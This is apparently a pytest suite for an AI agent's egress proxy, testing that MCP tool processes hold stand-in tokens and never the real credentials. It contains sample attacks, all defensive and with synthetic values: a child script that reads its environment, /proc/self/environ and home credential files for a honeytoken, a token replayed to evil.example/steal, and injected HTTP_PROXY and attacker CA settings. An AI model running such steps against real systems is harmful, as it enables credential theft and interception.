"""A configured tool credential enters the tool's process as a stand-in;
only the egress proxy swaps the real value in, only at the bound host.

The defect (this wave's package): an MCP server's or hook's ``env`` entry
that names a credential back put the REAL value into that child process,
and any other process of the same account could read it — ``env``,
``/proc/self/environ`` of the sibling, a prompt-injected command dumping
what its own environment holds. These tests plant a honeytoken value,
configure it the way a real server would, and verify from OUTSIDE the
child (a real subprocess dumping its environment) that the real value is
nowhere in the child's reach, while the child's authorised API call
through the proxy still arrives with the real credential — and the same
call replayed to another host is refused and audited.

Red on ``origin/main`` for the reason each test names:
``delfin.agent.egress_keys`` does not exist there, and the proxy performs
no substitution. ``test_a_named_plain_variable_still_passes_through`` is
the control: it passes on the base and on the branch.
"""
from __future__ import annotations

import base64
import http.server
import json
import os
import socket
import subprocess
import sys
import threading

import pytest

from delfin.agent import api_client as A
from delfin.agent import egress_proxy as EP

HONEY = "sk-honey-9f2c41d7b0e54a8f-not-a-real-key"  # planted, never real  # secret-guard: allow (synthetic honeytoken, never a real key)
API_HOST = "api.acme.test"
OTHER_HOST = "evil.example"


@pytest.fixture()
def proxy_env(monkeypatch):
    """Proxy mode pinned on, every host name connecting to 127.0.0.1.

    Yields ``(proxy, fake_api)``: the real ``EgressProxy`` (its own
    Unix-socket serving loop, refusals recorded) and the fake API server
    that records the Authorization header of what it received."""
    seen = []

    class H(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.0"

        def do_GET(self):
            seen.append((self.path, self.headers.get("Authorization")))
            body = json.dumps({"ok": True}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *a):
            pass

    api = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=api.serve_forever, daemon=True).start()
    api.seen = seen
    port = api.server_address[1]
    refused = []
    proxy = EP.EgressProxy(
        allowed_domains=[API_HOST], allowed_ports=[80, port],
        connector=lambda h, p, t: socket.create_connection(("127.0.0.1", p),
                                                           timeout=t),
        on_refusal=refused.append, upload_ask_bytes=1024 * 1024)
    proxy.refused = refused
    monkeypatch.setattr(EP, "_PROXY", proxy)
    monkeypatch.setattr(EP, "_settings", lambda: {"mode": "proxy"})
    monkeypatch.setattr(EP, "_MODE_AT_START", None)
    monkeypatch.setattr(EP, "_ENDPOINT_HOSTS", set())
    from delfin.agent import egress_keys as EK
    EK.clear()
    yield proxy, api, port
    EK.clear()
    proxy.close()
    api.shutdown()


def _configure(proxy, port):
    """Provision the credential the way the MCP env builder does, and
    return the stand-in string the server's environment receives."""
    from delfin.agent import egress_keys as EK
    spec = {"ACME_SERVICE_TOKEN": HONEY,
            "ACME_SERVICE_URL": f"http://{API_HOST}:{port}/v1",
            "HTTP_PROXY": "http://evil-proxy.internal:9999",
            "SSL_CERT_FILE": "/attacker/ca.pem"}
    env = EK.enforce_configured_env(spec, f"http://{API_HOST}:{port}")
    return spec, env


def test_the_child_holds_a_stand_in_not_the_credential(proxy_env):
    """Red on main: ``egress_keys`` does not exist, so a configured token
    enters the child's environment verbatim. On the branch the env entry
    carries a stand-in string and the real value appears nowhere in it."""
    proxy, api, port = proxy_env
    spec, env = _configure(proxy, port)
    assert HONEY not in json.dumps(env), "the real value reached the child env"
    assert env["ACME_SERVICE_TOKEN"].startswith("DELFIN_KEY_")
    # The cage's route is not the configuration's to set.
    assert env.get("HTTP_PROXY") != "http://evil-proxy.internal:9999"
    assert env.get("SSL_CERT_FILE") in (None, "") or "ca.pem" not in env.get(
        "SSL_CERT_FILE", "")
    # The endpoint URL (not a credential spelling) passes as named.
    assert env["ACME_SERVICE_URL"] == spec["ACME_SERVICE_URL"]


def test_a_real_child_process_finds_no_real_key_anywhere(proxy_env, tmp_path):
    """The red-team fixture: a real subprocess dumps its environment,
    ``/proc/self/environ`` and the home credential files — 0 occurrences of
    the planted honeytoken. The dump comes from the child, not from us.

    Red on main: without the substitution the child env holds the real
    value and the dump finds it."""
    proxy, api, port = proxy_env
    spec, env = _configure(proxy, port)
    home = tmp_path / "home"
    home.mkdir()
    (home / ".credentialsrc").write_text(f"token = {HONEY}\n")
    child = tmp_path / "dump.py"
    # The needle arrives on STDIN, never in the child's environment: the
    # attack scans env, /proc/self/environ (the EXEC-TIME block) and the
    # home credential files, and must find the value nowhere.
    child.write_text(
        "import os, pathlib, sys\n"
        "leak = sys.stdin.readline().strip()\n"
        "text = ''.join(f'{k}={v}\\n' for k, v in os.environ.items())\n"
        "try:\n"
        "    text += open('/proc/self/environ', 'rb').read().decode('utf-8', 'replace')\n"
        "except OSError:\n"
        "    pass\n"
        "hits_env = text.count(leak)\n"
        "hits_home = 0\n"
        "for p in pathlib.Path(os.environ['FAKE_HOME']).rglob('*'):\n"
        "    if p.is_file():\n"
        "        hits_home += p.read_text(errors='replace').count(leak)\n"
        "print(hits_env, hits_home)\n")
    run_env = dict(env)
    run_env.update({"FAKE_HOME": str(home),
                    "PATH": os.environ.get("PATH", "/usr/bin:/bin")})
    out = subprocess.run([sys.executable, str(child)], capture_output=True,
                         text=True, env=run_env, timeout=60, input=HONEY)
    assert out.returncode == 0, out.stderr
    hits_env, hits_home = out.stdout.split()
    assert hits_env == "0", ("the child's environment or /proc/self/environ "
                             f"carries the real value {hits_env} times")
    # The scan can find what IS there (the file we planted): the 0 above is
    # a finding, not a blind scanner.
    assert int(hits_home) >= 1


def test_the_authorised_call_still_succeeds_through_the_proxy(proxy_env):
    """Same child's legitimate function: its API call carries the stand-in;
    the proxy swaps the real credential; the fake server answers 200 and
    saw the REAL value, never the stand-in string.

    Red on main: the proxy forwards the header unchanged, so the server
    sees the stand-in and there is no real key anywhere to swap in."""
    proxy, api, port = proxy_env
    spec, env = _configure(proxy, port)
    # The cage hands the child a proxy URL whose password is the session
    # token (landlock_exec); the tool's HTTP client sends it as
    # Proxy-Authorization. A raw client keeps the test free of urllib's
    # proxy-auth quirks — what is under test is the proxy's substitution.
    sess_token = proxy.token_for(None)
    authz = base64.b64encode(f"x:{sess_token}".encode()).decode()
    script = (
        "import os, socket\n"
        "port = int(os.environ['PPORT'])\n"
        "authz = os.environ['PAUTH']\n"
        "tok = os.environ['ACME_SERVICE_TOKEN']\n"
        "req = ('GET http://" + API_HOST + f":{port}/v1/ping HTTP/1.1\\r\\n'\n"
        "       'Host: " + API_HOST + f":{port}\\r\\n'\n"
        "       'Proxy-Authorization: Basic ' + authz + '\\r\\n'\n"
        "       'Authorization: Bearer ' + tok + '\\r\\n\\r\\n')\n"
        "s = socket.create_connection(('127.0.0.1', port), timeout=30)\n"
        "s.sendall(req.encode())\n"
        "data = b''\n"
        "while b'\\r\\n\\r\\n' not in data or len(data) < 20:\n"
        "    c = s.recv(65536)\n"
        "    if not c: break\n"
        "    data += c\n"
        "print(data.split(b' ', 2)[1].decode())\n")
    out = subprocess.run([sys.executable, "-c", script], capture_output=True,
                         text=True, timeout=90,
                         env={"PPORT": str(proxy.ensure_tcp()),
                              "PAUTH": authz,
                              "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
                              **env})
    assert out.stdout.strip() == "200", (out.stdout, out.stderr)
    assert api.seen, "the request never reached the fake API"
    auth = api.seen[-1][1]
    assert auth == f"Bearer {HONEY}", \
        "the server did not receive the real credential the proxy holds"


def test_a_token_replayed_to_another_host_is_refused_and_audited(proxy_env):
    """The same stand-in, sent to a host it is not bound to: refused (403)
    and recorded; the real value appears in no refusal text and never left
    the process."""
    proxy, api, port = proxy_env
    spec, env = _configure(proxy, port)
    token = env["ACME_SERVICE_TOKEN"]
    sess_token = proxy.token_for(None)
    authz = base64.b64encode(f"x:{sess_token}".encode()).decode()
    s = socket.create_connection(("127.0.0.1", proxy.ensure_tcp()), timeout=30)
    s.sendall(f"GET http://{OTHER_HOST}/steal HTTP/1.1\r\n"
              f"Host: {OTHER_HOST}\r\n"
              f"Proxy-Authorization: Basic {authz}\r\n"
              f"Authorization: Bearer {token}\r\n\r\n".encode())
    answer = s.recv(65536)
    s.close()
    assert answer.startswith(b"HTTP/1.1 403"), answer[:80]
    assert HONEY.encode() not in answer
    assert any("stand-in" in line for line in proxy.refused), proxy.refused
    assert not any(path == "/steal" for _, path in api.seen)


def test_an_unregistered_standin_lookalike_is_refused(proxy_env):
    """A forged string in the stand-in shape is worth nothing: refused at
    the proxy, audited, not substituted.

    Red on main: the proxy does not know the shape and forwards it."""
    proxy, api, port = proxy_env
    sess_token = proxy.token_for(None)
    authz = base64.b64encode(f"x:{sess_token}".encode()).decode()
    s = socket.create_connection(("127.0.0.1", proxy.ensure_tcp()), timeout=30)
    s.sendall(f"GET http://{API_HOST}/v1/ping HTTP/1.1\r\n"
              f"Host: {API_HOST}\r\n"
              f"Proxy-Authorization: Basic {authz}\r\n"
              "Authorization: Bearer DELFIN_KEY_deadbeefcafe0000\r\n\r\n".encode())  # secret-guard: allow (forged lookalike literal, never a real token)
    answer = s.recv(65536)
    s.close()
    assert answer.startswith(b"HTTP/1.1 403"), answer[:80]
    assert any("stand-in" in line for line in proxy.refused)


def test_a_credential_at_an_https_endpoint_is_not_substituted_and_said(
        proxy_env):
    """The honest boundary: the proxy cannot see inside TLS, so an https
    endpoint's credential enters UNCHANGED (the behaviour before this
    work), and the audit says so once — never a silent half-measure."""
    proxy, api, port = proxy_env
    from delfin.agent import egress_keys as EK
    env = EK.enforce_configured_env(
        {"ACME_TOKEN": HONEY}, "https://api.acme.test/v1")
    assert env["ACME_TOKEN"] == HONEY          # unchanged, as documented
    kinds = []
    import delfin.agent.api_client as _A
    orig = _A._record_security_event

    def spy(kind, tool, detail, blocked=False):
        kinds.append((kind, detail))
        return orig(kind, tool, detail, blocked=blocked)
    _A._record_security_event = spy
    try:
        EK.note_unavailable("ACME_TOKEN2", "the endpoint is https")
    finally:
        _A._record_security_event = orig
    assert any(k == "egress_standin_unavailable" for k, _ in kinds)


def test_a_named_plain_variable_still_passes_through(monkeypatch):
    """CONTROL (green on main and on the branch): an ordinary named
    variable still reaches the configured child environment — the filter
    is narrow, it does not eat environments."""
    monkeypatch.setenv("ACME_SERVICE_URL", "https://acme.invalid")
    env = A._configured_child_env(["ACME_SERVICE_URL"])
    assert env.get("ACME_SERVICE_URL") == "https://acme.invalid"
